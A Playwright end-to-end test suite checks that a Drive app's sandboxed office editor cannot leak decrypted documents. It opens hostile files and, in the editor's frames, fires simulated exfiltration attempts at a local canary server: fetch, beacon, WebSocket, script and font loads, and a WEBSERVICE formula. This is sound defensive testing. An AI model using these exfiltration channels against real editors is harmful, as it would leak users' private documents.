/**
 * The office editor (web/office) holds decrypted files, so it must not be able to send them
 * anywhere (web/office/README.md, "Security"). These flows open hostile documents, files that
 * point at a "canary" web server on this machine in every way an office file can (external
 * images, linked templates, fields, formulas, hyperlinks), and then act as a compromised editor
 * would, trying every way a script has to reach that server. They fail if:
 *
 *   - the browser makes any request to a host other than Drive's and the editor's own, or any
 *     request from the editor's frames to anything but the editor's own origin;
 *   - the canary server is reached at all;
 *   - the editor's page lacks its Content-Security-Policy, or runs on Drive's origin when an
 *     office host exists, or can read Drive's storage;
 *   - plaintext typed into a document is left in the editor's or Drive's browser storage
 *     (localStorage, sessionStorage, IndexedDB, Cache Storage, service workers) after closing.
 *
 * Each flow runs twice: with Drive on http://localhost:<port>, which frames the editor from
 * http://office.localhost:<port> (as drive.<domain> frames office.<domain> in production), and
 * on 127.0.0.1, which has no office host and frames it from Drive's own origin (the single-host
 * setup; the network checks still apply, the isolation checks do not).
 *
 * Independent of the other specs: it signs in by itself and deletes its folders at the end.
 */
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { type BrowserContext, type Frame, type Page, expect, test } from '@playwright/test';

import { hostileFiles } from './fixtures/hostile-office';
import { deleteForever, handleOnboarding, openFolder, row } from './helpers';

const username = process.env.E2E_USERNAME || '';
const password = process.env.E2E_PASSWORD || '';
const port = Number(process.env.PORT || 4173);

// --- the canary -----------------------------------------------------------------------------------

/** A web server nothing should ever reach. */
const startCanary = async () => {
    const hits: string[] = [];
    const server = http.createServer((req, res) => {
        hits.push(`${req.method} ${req.url}`);
        res.writeHead(200, { 'access-control-allow-origin': '*', 'content-type': 'image/png' }).end();
    });
    server.on('upgrade', (req, socket) => {
        hits.push(`UPGRADE ${req.url}`);
        socket.destroy();
    });
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const { port: canaryPort } = server.address() as AddressInfo;
    return { url: `http://127.0.0.1:${canaryPort}`, hits, close: () => server.close() };
};

// --- what may be in the browser's storage --------------------------------------------------------

/** Every value this origin keeps (localStorage, sessionStorage, IndexedDB, Cache Storage), as text. */
const storageDump = (frame: Page | Frame) =>
    frame.evaluate(async () => {
        const text = (v: unknown): string => {
            if (v instanceof ArrayBuffer || ArrayBuffer.isView(v)) {
                const b = v instanceof ArrayBuffer ? new Uint8Array(v) : new Uint8Array(v.buffer, v.byteOffset, v.byteLength);
                return new TextDecoder('latin1').decode(b);
            }
            if (v instanceof Blob) {
                return '[blob]';
            }
            if (v && typeof v === 'object') {
                return Object.entries(v as Record<string, unknown>)
                    .map(([k, x]) => `${k}=${text(x)}`)
                    .join(' ');
            }
            return String(v);
        };
        const out = {
            localStorage: Object.keys(localStorage).map((k) => `${k}=${localStorage.getItem(k)}`),
            sessionStorage: Object.keys(sessionStorage).map((k) => `${k}=${sessionStorage.getItem(k)}`),
            indexedDB: [] as string[],
            caches: [] as string[],
            serviceWorkers: [] as string[],
        };
        for (const info of await indexedDB.databases()) {
            const db = await new Promise<IDBDatabase>((resolve, reject) => {
                const r = indexedDB.open(info.name!);
                r.onsuccess = () => resolve(r.result);
                r.onerror = () => reject(r.error);
            });
            for (const store of Array.from(db.objectStoreNames)) {
                const values = await new Promise<unknown[]>((resolve) => {
                    const r = db.transaction(store, 'readonly').objectStore(store).getAll();
                    r.onsuccess = () => resolve(r.result);
                    r.onerror = () => resolve([]);
                });
                out.indexedDB.push(`${info.name}/${store}: ${values.map(text).join('\n')}`);
            }
            db.close();
        }
        for (const name of await caches.keys()) {
            const cache = await caches.open(name);
            for (const req of await cache.keys()) {
                const res = await cache.match(req);
                out.caches.push(`${name} ${req.url} ${res ? await res.text() : ''}`);
            }
        }
        for (const reg of await navigator.serviceWorker.getRegistrations()) {
            out.serviceWorkers.push(reg.scope);
        }
        return out;
    });

// --- the flows ------------------------------------------------------------------------------------

for (const setup of [
    { label: 'own origin', drive: `http://localhost:${port}`, editor: `http://office.localhost:${port}`, isolated: true },
    { label: 'single host', drive: `http://127.0.0.1:${port}`, editor: `http://127.0.0.1:${port}`, isolated: false },
]) {
    test.describe(`office isolation (${setup.label})`, () => {
        test.describe.configure({ mode: 'serial' });

        const run = Date.now().toString(36) + (setup.isolated ? 'i' : 's');
        const folderName = `e2e-office-isolation-${run}`;
        const marker = `Secret${run}`;
        const typed = `Typed${run}`;
        let context: BrowserContext;
        let page: Page;
        let canary: Awaited<ReturnType<typeof startCanary>>;
        // Every request the browser made, less those it refused to send (blocked by a CSP).
        const requests: { url: string; frame: string; blocked?: string; failed?: string }[] = [];
        const byRequest = new Map<unknown, (typeof requests)[number]>();
        const sockets: string[] = [];
        // The revision each opened file's co-editing room started from, by the file's volume~link
        // (the editor's first checkpoint names it).
        const revisions = new Map<string, string>();

        test.beforeAll(async ({ browser }) => {
            canary = await startCanary();
            // What the browser blocks on its way to the canary is the test passing, not a
            // violation of the apps' policy to report (scripts/csp-check.ts).
            await fetch(`http://127.0.0.1:${port}/__csp-expect`, { method: 'POST', body: canary.url });
            context = await browser.newContext({ baseURL: setup.drive, viewport: { width: 1280, height: 800 } });
            context.on('request', (req) => {
                let frame = '';
                try {
                    frame = req.frame().url();
                } catch {
                    /* a worker or service worker */
                }
                const entry = { url: req.url(), frame };
                requests.push(entry);
                byRequest.set(req, entry);
            });
            context.on('requestfailed', (req) => {
                const error = req.failure()?.errorText || '';
                const entry = byRequest.get(req);
                if (entry && /^csp$|ERR_BLOCKED_BY_CSP/.test(error)) {
                    entry.blocked = error;
                } else if (entry) {
                    entry.failed = error;
                }
            });
            page = await context.newPage();
            page.on('websocket', (ws) => {
                sockets.push(ws.url());
                ws.on('framesent', ({ payload }) => {
                    try {
                        const f = JSON.parse(String(payload));
                        if (f.t === 'cp' && typeof f.rev === 'string') {
                            revisions.set(f.rev.split('~').slice(0, 2).join('~'), f.rev);
                        }
                    } catch {
                        /* not a frame of ours */
                    }
                });
            });
            await handleOnboarding(page);
        });

        test.afterAll(async () => {
            try {
                if (page && !page.isClosed()) {
                    await page.goto('/');
                    await deleteForever(page, [folderName]);
                }
            } catch (error) {
                console.warn(`office isolation: could not delete ${folderName}: ${String(error)}`);
            }
            await context?.close();
            canary?.close();
        });

        /** The frame of our editor page, and ONLYOFFICE's own frame inside it. */
        const editorFrames = () => {
            const outer = page.frames().find((f) => f.url().includes('/assets/office/editor.html'));
            const inner = page.frames().find((f) => f.name() === 'frameEditor');
            return { outer: outer!, inner: inner! };
        };

        const waitForEditor = async () => {
            await expect(page).toHaveURL(/\/office\//, { timeout: 60_000 });
            await expect(page.getByTestId('office-status')).toHaveAttribute('data-status', /^(saved|ready)$/, { timeout: 120_000 });
            const editor = page.frameLocator('iframe[src*="/assets/office/editor.html"]').frameLocator('iframe[name="frameEditor"]');
            await expect(editor.locator('#editor_sdk, #ws-canvas-outer').first()).toBeVisible({ timeout: 60_000 });
            await page.waitForTimeout(1500);
            await page.keyboard.press('Escape');
        };

        const closeEditor = async () => {
            await page.getByTestId('office-close').click();
            await expect(page.getByTestId('office-editor')).toBeHidden({ timeout: 30_000 });
        };

        /** No request left this machine's two origins, and the editor's frames reached only their own. */
        const expectNoLeaks = () => {
            const allowed = new Set([setup.drive, setup.editor]);
            const sent = requests.filter((r) => !r.blocked);
            const outside = sent.filter((r) => !/^(blob|data):/.test(r.url) && !allowed.has(new URL(r.url).origin));
            expect(outside, 'requests to other hosts').toEqual([]);
            const fromEditor = sent.filter(
                (r) => r.frame.startsWith(`${setup.editor}/assets/office/`) && !/^(blob|data):/.test(r.url) && new URL(r.url).origin !== setup.editor
            );
            expect(fromEditor, "requests from the editor's frames to another origin").toEqual([]);
            const badSockets = sockets.filter((u) => new URL(u.replace(/^ws/, 'http')).origin !== setup.editor);
            expect(badSockets, 'websockets to anything but the editor origin').toEqual([]);
            expect(canary.hits, 'requests that reached the canary server').toEqual([]);
        };

        test(`office isolation (${setup.label}): set up`, async () => {
            test.skip(!username || !password, 'Set E2E_USERNAME and E2E_PASSWORD.');
            await page.goto('/login');
            await page.locator('#username').fill(username);
            await page.locator('#password').fill(password);
            await page.getByRole('button', { name: 'Sign in' }).click();
            await expect(page.getByTestId('toolbar-new-folder')).toBeVisible({ timeout: 60_000 });
            await page.getByTestId('toolbar-new-folder').click();
            await page.getByTestId('input-new-folder-name').fill(folderName);
            await page.getByRole('button', { name: 'Create', exact: true }).click();
            await openFolder(page, folderName);
            await page.getByRole('button', { name: 'New', exact: true }).first().click();
            const [chooser] = await Promise.all([page.waitForEvent('filechooser'), page.getByTestId('dropdown-upload-file').click()]);
            await chooser.setFiles(hostileFiles(canary.url, marker));
            for (const name of ['hostile.docx', 'hostile.xlsx', 'hostile.pptx']) {
                await expect(row(page, name)).toBeVisible({ timeout: 60_000 });
            }
        });

        test(`office isolation (${setup.label}): the editor's page has its policy and its own origin`, async () => {
            const [response] = await Promise.all([
                page.waitForResponse((r) => r.url().includes('/assets/office/editor.html')),
                row(page, 'hostile.docx').dblclick(),
            ]);
            await waitForEditor();
            expect(new URL(response.url()).origin).toBe(setup.editor);
            const csp = (await response.allHeaders())['content-security-policy'] || '';
            expect(csp).toContain("default-src 'none'");
            expect(csp).toContain("connect-src 'self' blob: data:");
            expect(csp).toContain("img-src 'self' blob: data:");
            expect(csp).toContain('frame-ancestors');
            const sandbox = await page.locator('iframe[src*="/assets/office/editor.html"]').getAttribute('sandbox');
            expect(sandbox?.split(/\s+/).sort()).toEqual(['allow-modals', 'allow-same-origin', 'allow-scripts']);
            if (setup.isolated) {
                // Drive's storage, keys and session are out of the editor's reach.
                const { outer, inner } = editorFrames();
                for (const frame of [outer, inner]) {
                    expect(await frame.evaluate(() => location.origin)).toBe(setup.editor);
                    const reach = await frame.evaluate(() => {
                        try {
                            return String(window.top!.localStorage.length);
                        } catch (e) {
                            return (e as Error).name;
                        }
                    });
                    expect(reach).toBe('SecurityError');
                }
            }
            await closeEditor();
            expectNoLeaks();
        });

        test(`office isolation (${setup.label}): hostile documents reach nothing`, async () => {
            for (const name of ['hostile.docx', 'hostile.xlsx', 'hostile.pptx']) {
                await row(page, name).dblclick();
                await waitForEditor();
                // Let anything the document asks for be asked for.
                await page.waitForTimeout(3000);
                await page.screenshot({ path: `results/office-isolation-${name.replace('.', '-')}-${setup.isolated ? 'own' : 'single'}.png` });
                await closeEditor();
            }
            expectNoLeaks();
        });

        test(`office isolation (${setup.label}): a compromised editor cannot send anything out`, async () => {
            await row(page, 'hostile.xlsx').dblclick();
            await waitForEditor();
            // Typed formulas that fetch: recalculated live.
            await page.mouse.click(400, 400);
            await page.keyboard.type(`=WEBSERVICE("${canary.url}/typed-webservice")`);
            await page.keyboard.press('Enter');
            await page.waitForTimeout(1500);
            // Script in the editor's frames, as an exploit in the editor would run it.
            const { outer, inner } = editorFrames();
            for (const frame of [outer, inner]) {
                const results = await frame.evaluate(async (url) => {
                    const tries: Record<string, string> = {};
                    const attempt = async (what: string, f: () => Promise<unknown> | unknown) => {
                        try {
                            await f();
                            tries[what] = 'no error';
                        } catch (e) {
                            tries[what] = (e as Error).name || 'error';
                        }
                    };
                    await attempt('fetch', () => fetch(`${url}/fetch`));
                    await attempt('fetch no-cors', () => fetch(`${url}/fetch-no-cors`, { mode: 'no-cors' }));
                    await attempt('xhr', () => new Promise((resolve, reject) => {
                        const x = new XMLHttpRequest();
                        x.open('GET', `${url}/xhr`);
                        x.onload = resolve;
                        x.onerror = () => reject(new Error('xhr'));
                        x.send();
                    }));
                    await attempt('beacon', () => {
                        if (!navigator.sendBeacon(`${url}/beacon`, 'x')) {
                            throw new Error('refused');
                        }
                    });
                    await attempt('image', () => new Promise((resolve, reject) => {
                        const img = new Image();
                        img.onload = resolve;
                        img.onerror = () => reject(new Error('image'));
                        img.src = `${url}/image.png`;
                    }));
                    await attempt('websocket', () => new Promise((resolve, reject) => {
                        const ws = new WebSocket(`${url.replace('http', 'ws')}/ws`);
                        ws.onopen = resolve;
                        ws.onerror = () => reject(new Error('websocket'));
                    }));
                    await attempt('script', () => new Promise((resolve, reject) => {
                        const s = document.createElement('script');
                        s.src = `${url}/script.js`;
                        s.onload = resolve;
                        s.onerror = () => reject(new Error('script'));
                        document.head.appendChild(s);
                    }));
                    await attempt('stylesheet', () => new Promise((resolve, reject) => {
                        const l = document.createElement('link');
                        l.rel = 'stylesheet';
                        l.href = `${url}/style.css`;
                        l.onload = resolve;
                        l.onerror = () => reject(new Error('stylesheet'));
                        document.head.appendChild(l);
                    }));
                    await attempt('font', () => new FontFace('Canary', `url(${url}/font.woff2)`).load());
                    await attempt('frame', () => new Promise((resolve) => {
                        const f = document.createElement('iframe');
                        f.src = `${url}/frame`;
                        document.body.appendChild(f);
                        setTimeout(resolve, 1000);
                    }));
                    await attempt('worker', () => new Worker(`${url}/worker.js`));
                    await attempt('popup', () => {
                        if (window.open(`${url}/popup`)) {
                            throw new Error('opened');
                        }
                    });
                    await attempt('prefetch', () => new Promise((resolve) => {
                        const l = document.createElement('link');
                        l.rel = 'prefetch';
                        l.href = `${url}/prefetch`;
                        document.head.appendChild(l);
                        setTimeout(resolve, 500);
                    }));
                    return tries;
                }, canary.url);
                console.log(`office isolation (${setup.label}): ${frame === outer ? 'editor.html' : 'frameEditor'}: ${JSON.stringify(results)}`);
            }
            // Asking Drive for a "saved version" gets versions of the open file only: a checkpoint
            // on the relay (written by the server or another editor) or an exploit in the editor
            // must not get Drive to decrypt another file into this one.
            const open = decodeURIComponent(new URL(page.url()).pathname).match(/\/office\/([^/]+)\/([^/]+)/)!;
            const own = revisions.get(`${open[1]}~${open[2]}`);
            const others = [...revisions.values()].filter((r) => r !== own);
            expect(own, 'the open file\'s revision').toBeTruthy();
            expect(others.length, 'revisions of the files opened before').toBeGreaterThan(0);
            const ask = (rev: string) =>
                outer.evaluate(
                    ([rev, drive]) =>
                        new Promise<{ type: string; bytes: number }>((resolve) => {
                            const on = (ev: MessageEvent) => {
                                const m = ev.data || {};
                                if ((m.vdOffice === 'revision' || m.vdOffice === 'revisionFailed') && m.rev === rev) {
                                    window.removeEventListener('message', on);
                                    resolve({ type: m.vdOffice, bytes: m.bytes ? m.bytes.byteLength : 0 });
                                }
                            };
                            window.addEventListener('message', on);
                            window.parent.postMessage({ vdOffice: 'needRevision', rev }, drive);
                        }),
                    [rev, setup.drive]
                );
            expect((await ask(own!)).type, "the open file's own version").toBe('revision');
            for (const rev of [...others, `${own}~x`, `${others[0]}#${own}`]) {
                expect(await ask(rev), `another file's version (${rev})`).toEqual({ type: 'revisionFailed', bytes: 0 });
            }
            // A link opened from the document goes through Drive, which asks first.
            const dialog = page.waitForEvent('dialog');
            await inner.evaluate((url) => window.open(`${url}/link-from-document`), canary.url);
            const d = await dialog;
            expect(d.message()).toContain(`${canary.url}/link-from-document`);
            await d.dismiss();
            // The editor's own page navigating itself away is blocked by Drive's frame-src.
            if (setup.isolated) {
                await outer.evaluate((url) => {
                    location.href = `${url}/navigate-away`;
                }, canary.url).catch(() => {});
                await page.waitForTimeout(1500);
            }
            expectNoLeaks();
            await page.goto('/');
            await openFolder(page, folderName);
        });

        test(`office isolation (${setup.label}): no plaintext is left in the browser after closing`, async () => {
            await row(page, 'hostile.docx').dblclick();
            await waitForEditor();
            await page.mouse.click(640, 300);
            await page.keyboard.type(typed, { delay: 20 });
            await page.keyboard.press('Enter');
            await page.getByTestId('office-save').click();
            await expect(page.getByTestId('office-status')).toHaveAttribute('data-status', 'saved', { timeout: 60_000 });
            if (setup.isolated) {
                // ONLYOFFICE keeps its settings here while it runs; they must be gone after closing.
                const keys = await editorFrames().inner.evaluate(() => Object.keys(localStorage));
                console.log(`office isolation: the editor's localStorage while open: ${keys.length} keys`);
                expect(keys.length).toBeGreaterThan(0);
            }
            await closeEditor();
            // Drive's origin: nothing of the document's text.
            const drive = JSON.stringify(await storageDump(page));
            expect(drive).not.toContain(typed);
            expect(drive).not.toContain(marker);
            if (setup.isolated) {
                // The editor's origin, from a page of its own (any page there; this one is a 404).
                const probe = await context.newPage();
                await probe.goto(`${setup.editor}/assets/office/no-such-page`);
                const dump = await storageDump(probe);
                expect(dump, "the editor origin's storage after closing").toEqual({
                    localStorage: [],
                    sessionStorage: [],
                    indexedDB: [],
                    caches: [],
                    serviceWorkers: [],
                });
                await probe.close();
            } else {
                // The editor on Drive's origin: no service worker of its own.
                const scopes = await page.evaluate(async () => (await navigator.serviceWorker.getRegistrations()).map((r) => r.active?.scriptURL || ''));
                expect(scopes.filter((u) => u.includes('document_editor'))).toEqual([]);
            }
            expectNoLeaks();
        });
    });
}
